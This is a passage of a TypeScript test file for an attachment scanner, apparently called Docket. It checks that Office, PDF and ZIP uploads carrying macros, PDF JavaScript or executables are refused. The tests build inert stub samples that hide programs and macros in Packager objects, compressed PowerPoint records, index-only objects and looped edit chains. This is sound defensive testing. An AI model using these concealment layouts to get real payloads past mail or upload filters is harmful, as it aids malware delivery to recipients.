    expect(await inspectFile(message('Report.doc', cfb({ WordDocument: '\0'.repeat(64), 'Macros/VBA/dir': 'x' })), 'a.msg')).toBe(REFUSED.macros)
    expect(await inspectFile(message('Scope.pdf', text('%PDF-1.7\n2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj')), 'a.msg')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(message('bundle.zip', await zip({ 'readme.txt': 'hi', 'tools/update.exe': 'MZ' })), 'a.msg')).toBe(REFUSED.program)
    expect(await inspectFile(message('bundle.zip', await zip({ 'inner/Figures.xlsx': await xlsm() }, true)), 'a.msg')).toBe(REFUSED.macros)
    expect(await inspectFile(message('backup.7z', text('7z')), 'a.msg')).toBe(REFUSED.unreadable)
    // Ordinary attachments pass.
    expect(await inspectFile(message('Figures.xlsx', await xlsx()), 'a.msg')).toBeNull()
    expect(await inspectFile(message('Scope.pdf', text('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj')), 'a.msg')).toBeNull()
    expect(await inspectFile(message('bundle.zip', await zip({ 'readme.txt': 'hi', 'Figures.xlsx': await xlsx() })), 'a.msg')).toBeNull()
  })
})

describe('files embedded in the older Office files', () => {
  const scripted = text('%PDF-1.7\n2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj')
  const plainPdf = text('%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj')
  /** A file as Packager wraps it: a size, the label, where it came from, a temporary path, then its bytes. */
  const packager = (name: string, data: Uint8Array) => {
    const temp = `C:\\Users\\me\\AppData\\Local\\Temp\\${name}`
    const rest = join(le(2, 2), text(`${name}\0C:\\Docs\\${name}\0`), le(0x00030000, 4), le(temp.length + 1, 4), text(`${temp}\0`), le(data.length, 4), data)
    return join(le(rest.length, 4), rest)
  }

  it('holds a packaged file to the rules it would be held to uploaded on its own', async () => {
    const doc = (data: Uint8Array) => cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/\x01Ole10Native': data })
    expect(await inspectFile(doc(packager('Scope.pdf', scripted)), 'a.doc')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(doc(packager('Report.doc', cfb({ WordDocument: '\0'.repeat(64), 'Macros/VBA/dir': 'x' }))), 'a.doc')).toBe(REFUSED.macros)
    expect(await inspectFile(doc(packager('Scope.pdf', plainPdf)), 'a.doc')).toBeNull()
    expect(await inspectFile(doc(packager('notes.txt', text('hello'))), 'a.doc')).toBeNull()
  })

  it('checks an object kept as its own file (CONTENTS) as whatever it starts like', async () => {
    const doc = (data: Uint8Array) => cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/CONTENTS': data })
    expect(await inspectFile(doc(scripted), 'a.doc')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(cfb({ Workbook: 'x', 'MBD0001/CONTENTS': cfb({ WordDocument: '\0'.repeat(64), 'Macros/VBA/dir': 'x' }) }), 'a.xls')).toBe(REFUSED.macros)
    expect(await inspectFile(doc(plainPdf), 'a.doc')).toBeNull()
    // Another program's own data, which is nothing Docket knows.
    expect(await inspectFile(doc(Uint8Array.of(1, 2, 3, 4, 5, 6, 7, 8)), 'a.doc')).toBeNull()
  })

  it('opens them no deeper than other nesting', async () => {
    let inner = cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/CONTENTS': plainPdf })
    for (let i = 0; i < 4; i++) inner = cfb({ WordDocument: '\0'.repeat(64), 'ObjectPool/_1/CONTENTS': inner })
    expect(await inspectFile(inner, 'a.doc')).toBe(REFUSED.unreadable)
  })
})

describe('a presentation read as PowerPoint reads it', () => {
  const packed = async (inner: Uint8Array) => {
    const squeezed = new Uint8Array(await new Response(new Blob([inner as BlobPart]).stream().pipeThrough(new CompressionStream('deflate'))).arrayBuffer())
    return join(le(0x0010, 2), le(0x1011, 2), le(squeezed.length + 4, 4), le(inner.length, 4), squeezed)
  }

  it('opens an object tucked inside another record, which PowerPoint reaches by where it starts', async () => {
    const hidden = await packed(cfb({ '\x01Ole10Native': packaged('invoice.exe') }))
    // An atom of a kind nothing reads, whose bytes hold the object.
    const atom = join(le(0x0000, 2), le(0x0ff0, 2), le(hidden.length, 4), hidden)
    expect(await inspectFile(cfb({ 'PowerPoint Document': atom }), 'a.ppt')).toBe(REFUSED.program)
    const macros = await packed(cfb({ '_VBA_PROJECT_CUR/VBA/dir': 'x' }))
    expect(await inspectFile(cfb({ 'PowerPoint Document': join(le(0x0000, 2), le(0x0ff0, 2), le(macros.length, 4), macros) }), 'a.ppt')).toBe(REFUSED.macros)
    const fine = await packed(cfb({ '\x01Ole10Native': packaged('terms.pdf') }))
    expect(await inspectFile(cfb({ 'PowerPoint Document': join(le(0x0000, 2), le(0x0ff0, 2), le(fine.length, 4), fine) }), 'a.ppt')).toBeNull()
  })

  it('opens an object its own index points to, whatever head that record has', async () => {
    // An object record whose head (0x0020) the scan for objects doesn't take.
    const object = await packed(cfb({ '\x01Ole10Native': packaged('invoice.exe') }))
    object.set(le(0x0020, 2), 0)
    // Then a directory naming it as record 1, and the edit that names the directory.
    const directory = join(le(0x0000, 2), le(0x1772, 2), le(8, 4), le((1 << 20) | 1, 4), le(0, 4))
    const editAt = object.length + directory.length
    const edit = join(le(0x0000, 2), le(0x0ff5, 2), le(28, 4), le(0, 4), le(3, 2), Uint8Array.of(0, 3), le(0, 4), le(object.length, 4), new Uint8Array(12))
    const currentUser = join(le(0x0000, 2), le(0x0ff6, 2), le(20, 4), le(0x14, 4), le(0xe391c05f, 4), le(editAt, 4), new Uint8Array(8))
    const deck = join(object, directory, edit)
    expect(await inspectFile(cfb({ 'PowerPoint Document': deck, 'Current User': currentUser }), 'a.ppt')).toBe(REFUSED.program)
    // Without the index nothing leads to it, and PowerPoint would not open it either.
    expect(await inspectFile(cfb({ 'PowerPoint Document': deck }), 'a.ppt')).toBeNull()
    // An edit that names itself as the one before is read once.
    const looped = join(object, directory, join(edit.subarray(0, 16), le(editAt, 4), edit.subarray(20)))
    expect(await inspectFile(cfb({ 'PowerPoint Document': looped, 'Current User': currentUser }), 'a.ppt')).toBe(REFUSED.program)
  })
})
